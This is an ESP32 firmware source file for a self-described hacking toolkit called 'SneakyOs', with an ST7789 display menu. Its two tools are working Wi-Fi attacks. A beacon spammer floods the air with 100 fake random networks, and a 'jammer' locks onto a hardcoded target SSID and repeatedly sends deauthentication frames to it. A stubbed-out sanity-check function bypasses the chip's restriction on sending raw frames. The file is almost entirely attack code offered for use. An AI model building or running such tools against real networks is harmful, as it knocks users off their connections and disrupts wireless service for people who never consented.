/*
================================================================================
   SneakyOs - v1.0
   An ESP32-based hacking toolkit.
   Created by Jules.
================================================================================
*/

#include <WiFi.h>
#include "esp_wifi.h"
#include <Adafruit_GFX.h>
#include <Adafruit_ST7789.h>
#include <SPI.h>

// ================================================================================
// CONFIGURAZIONE HARDWARE
// ================================================================================
#define TFT_CS     15
#define TFT_DC     2
#define TFT_RST    4
#define BOOT_BUTTON 0
Adafruit_ST7789 tft = Adafruit_ST7789(TFT_CS, TFT_DC, TFT_RST);

// ================================================================================
// STATI E MENU
// ================================================================================
enum AppState {
    MAIN_MENU,
    BEACON_SPAMMER_APP,
    WIFI_JAMMER_APP
};
AppState currentState = MAIN_MENU;

int selected_index = 0;
const char* menu_options[] = {
    "Beacon Spammer",
    "Wi-Fi Jammer"
};
const int menu_options_count = 2;

// ================================================================================
// BEACON SPAMMER - VARIABILI
// ================================================================================
#define BEACON_NUM_NETWORKS 100
#define BEACON_SSID_LEN 16
#define BEACON_CHANGE_INTERVAL 10000

char beacon_ssids[BEACON_NUM_NETWORKS][BEACON_SSID_LEN + 1];
uint8_t beacon_macs[BEACON_NUM_NETWORKS][6];
unsigned long beacon_last_change_time = 0;
bool beacon_spammer_active = false;

uint8_t beacon_packet[] = {
    0x80, 0x00, 0x00, 0x00, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06,
    0x00, 0x00, 0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07,
    0x64, 0x00, 0x31, 0x04, 0x00, 0x00,
    0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c,
    0x03, 0x01, 0x01
};


// ================================================================================
// WIFI JAMMER - VARIABILI
// ================================================================================
const char* JAMMER_TARGET_SSID = "SKYWIFI_JXEFE";
wifi_ap_record_t jammer_target_ap;
bool jammer_target_locked = false;
bool jammer_active = false;

static const uint8_t deauth_frame_default[] = {
    0xc0, 0x00, 0x3a, 0x01, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0xf0, 0xff, 0x02, 0x00
};

// This function is the key to bypassing the Wi-Fi stack's restrictions.
int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3){
    return 0;
}

// ================================================================================
// GESTIONE PULSANTE
// ================================================================================
unsigned long press_start_time = 0;
bool is_pressing = false;
int press_count = 0;
#define DOUBLE_CLICK_TIME 400
#define LONG_PRESS_TIME 600

// ================================================================================
// PROTOTIPI FUNZIONI
// ================================================================================
void draw_main_menu();
void handle_button();
void handle_navigation();
void run_beacon_spammer();
void run_wifi_jammer();
void display_message(const char* line1, const char* line2);

// ================================================================================
// SETUP E LOOP PRINCIPALE
// ================================================================================
void run_boot_screen() {
    tft.init(170, 320);
    tft.setRotation(3); // Rotazione orizzontale con USB-C a destra
    tft.fillScreen(ST77XX_BLACK);
    tft.setTextSize(4);
    tft.setTextColor(0x780F); // Viola
    tft.setCursor(40, 70);
    tft.println("SneakyOs");
    delay(3000);
    draw_main_menu();
}

void setup() {
    Serial.begin(115200);
    pinMode(BOOT_BUTTON, INPUT_PULLUP);
    run_boot_screen();
}

void loop() {
    handle_button();
    handle_navigation();

    if (currentState == BEACON_SPAMMER_APP) {
        run_beacon_spammer();
    } else if (currentState == WIFI_JAMMER_APP) {
        run_wifi_jammer();
    }
}

// ================================================================================
// FUNZIONI DI DISEGNO E INTERFACCIA
// ================================================================================
void draw_main_menu() {
    tft.fillScreen(ST77XX_BLACK);

    // Disegna l'opzione del menu
    tft.setTextSize(3);
    tft.setTextColor(0x780F); // Viola
    tft.setCursor(20, 80);
    tft.println(menu_options[selected_index]);

    // Disegna il contatore
    char counter[10];
    sprintf(counter, "%d/%d", selected_index + 1, menu_options_count);
    tft.setTextSize(2);
    tft.setCursor(tft.width() - 70, 10);
    tft.println(counter);
}

void display_message(const char* line1, const char* line2) {
    tft.fillScreen(ST77XX_BLACK);
    tft.setTextSize(3);
    tft.setTextColor(0x780F); // Viola
    tft.setCursor(20, 80);
    tft.println(line1);
    tft.setCursor(20, 120);
    tft.println(line2);
}


// ================================================================================
// LOGICA DI NAVIGAZIONE
// ================================================================================
void handle_button() {
    bool button_state = (digitalRead(BOOT_BUTTON) == LOW);
    unsigned long current_time = millis();

    if (button_state && !is_pressing) {
        is_pressing = true;
        press_start_time = current_time;
    } else if (!button_state && is_pressing) {
        is_pressing = false;
        if (current_time - press_start_time < LONG_PRESS_TIME) {
            press_count++;
        }
    }
}

void handle_navigation() {
    unsigned long current_time = millis();

    // Gestione del doppio click per tornare indietro
    if (press_count >= 2) {
        if (currentState != MAIN_MENU) {
            currentState = MAIN_MENU;
            selected_index = 0;
            beacon_spammer_active = false; // Reset app state
            jammer_active = false;       // Reset app state
            WiFi.mode(WIFI_OFF); // Turn off WiFi to save power
            draw_main_menu();
        }
        press_count = 0;
        return;
    }

    // Timeout per i click singoli
    if (press_count == 1 && !is_pressing && (current_time - press_start_time > DOUBLE_CLICK_TIME)) {
        if (currentState == MAIN_MENU) {
            selected_index = (selected_index + 1) % menu_options_count;
            draw_main_menu();
        }
        press_count = 0;
    }

    // Gestione della pressione lunga
    if (is_pressing && (current_time - press_start_time > LONG_PRESS_TIME)) {
        if (currentState == MAIN_MENU) {
            if (selected_index == 0) {
                currentState = BEACON_SPAMMER_APP;
                display_message("Beacon Spammer", "Starting...");
            } else if (selected_index == 1) {
                currentState = WIFI_JAMMER_APP;
                display_message("Wi-Fi Jammer", "Starting...");
            }
        }
        is_pressing = false; // Prevents re-triggering
        press_count = 0;
    }
}

// ================================================================================
// APPLICAZIONI
// ================================================================================
void generate_random_mac(uint8_t *mac) {
    for(int i = 0; i < 6; i++) mac[i] = random(256);
}

void generate_random_ssid(char *ssid, int len) {
    const char charset[] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    for (int i = 0; i < len; i++) ssid[i] = charset[random(sizeof(charset) - 1)];
    ssid[len] = '\0';
}

void generate_beacon_list() {
    for (int i = 0; i < BEACON_NUM_NETWORKS; i++) {
        generate_random_ssid(beacon_ssids[i], BEACON_SSID_LEN);
        generate_random_mac(beacon_macs[i]);
    }
}

void run_beacon_spammer() {
    if (!beacon_spammer_active) {
        display_message("Beacon Spammer", "ATTIVO");
        WiFi.mode(WIFI_STA);
        WiFi.disconnect();
        wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
        esp_wifi_init(&cfg);
        esp_wifi_set_storage(WIFI_STORAGE_RAM);
        esp_wifi_set_mode(WIFI_MODE_STA);
        esp_wifi_start();
        esp_wifi_set_max_tx_power(84);
        esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);
        generate_beacon_list();
        beacon_last_change_time = millis();
        beacon_spammer_active = true;
    }

    if (millis() - beacon_last_change_time > BEACON_CHANGE_INTERVAL) {
        generate_beacon_list();
        beacon_last_change_time = millis();
    }

    for (int i = 0; i < BEACON_NUM_NETWORKS; i++) {
        uint8_t packet[128];
        memcpy(packet, beacon_packet, sizeof(beacon_packet));
        memcpy(&packet[10], beacon_macs[i], 6);
        memcpy(&packet[16], beacon_macs[i], 6);
        int ssid_len = strlen(beacon_ssids[i]);
        packet[37] = ssid_len;
        memcpy(&packet[38], beacon_ssids[i], ssid_len);
        int packet_size = sizeof(beacon_packet) + ssid_len;
        esp_wifi_80211_tx(WIFI_IF_STA, packet, packet_size, false);
        delay(1);
    }
}

void wsl_bypasser_send_deauth_frame(const wifi_ap_record_t *ap_record){
    uint8_t deauth_frame[sizeof(deauth_frame_default)];
    memcpy(deauth_frame, deauth_frame_default, sizeof(deauth_frame_default));
    memcpy(&deauth_frame[10], ap_record->bssid, 6);
    memcpy(&deauth_frame[16], ap_record->bssid, 6);
    esp_wifi_80211_tx(WIFI_IF_STA, deauth_frame, sizeof(deauth_frame), false);
}

void scan_for_jammer_target() {
    display_message("Wi-Fi Jammer", "Scanning...");
    int n = WiFi.scanNetworks();
    for (int i = 0; i < n; ++i) {
        if (strcmp(JAMMER_TARGET_SSID, WiFi.SSID(i).c_str()) == 0) {
            jammer_target_ap.rssi = WiFi.RSSI(i);
            jammer_target_ap.authmode = WiFi.encryptionType(i);
            jammer_target_ap.primary = WiFi.channel(i);
            memcpy(jammer_target_ap.bssid, WiFi.BSSID(i), 6);
            jammer_target_locked = true;
            return;
        }
    }
}

void run_wifi_jammer() {
    if (!jammer_active) {
        WiFi.mode(WIFI_STA);
        WiFi.disconnect();
        wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
        esp_wifi_init(&cfg);
        esp_wifi_set_storage(WIFI_STORAGE_RAM);
        esp_wifi_set_mode(WIFI_MODE_STA);
        esp_wifi_start();
        esp_wifi_set_max_tx_power(84);
        scan_for_jammer_target();
        if (jammer_target_locked) {
            esp_wifi_set_channel(jammer_target_ap.primary, WIFI_SECOND_CHAN_NONE);
            display_message("Wi-Fi Jammer", "Target Locked!");
            delay(1000);
            display_message("Wi-Fi Jammer", "ATTACKING!");
        }
        jammer_active = true;
    }

    if (jammer_target_locked) {
        wsl_bypasser_send_deauth_frame(&jammer_target_ap);
    } else {
        display_message("Wi-Fi Jammer", "Target NOT Found");
        delay(3000);
        scan_for_jammer_target();
    }
}
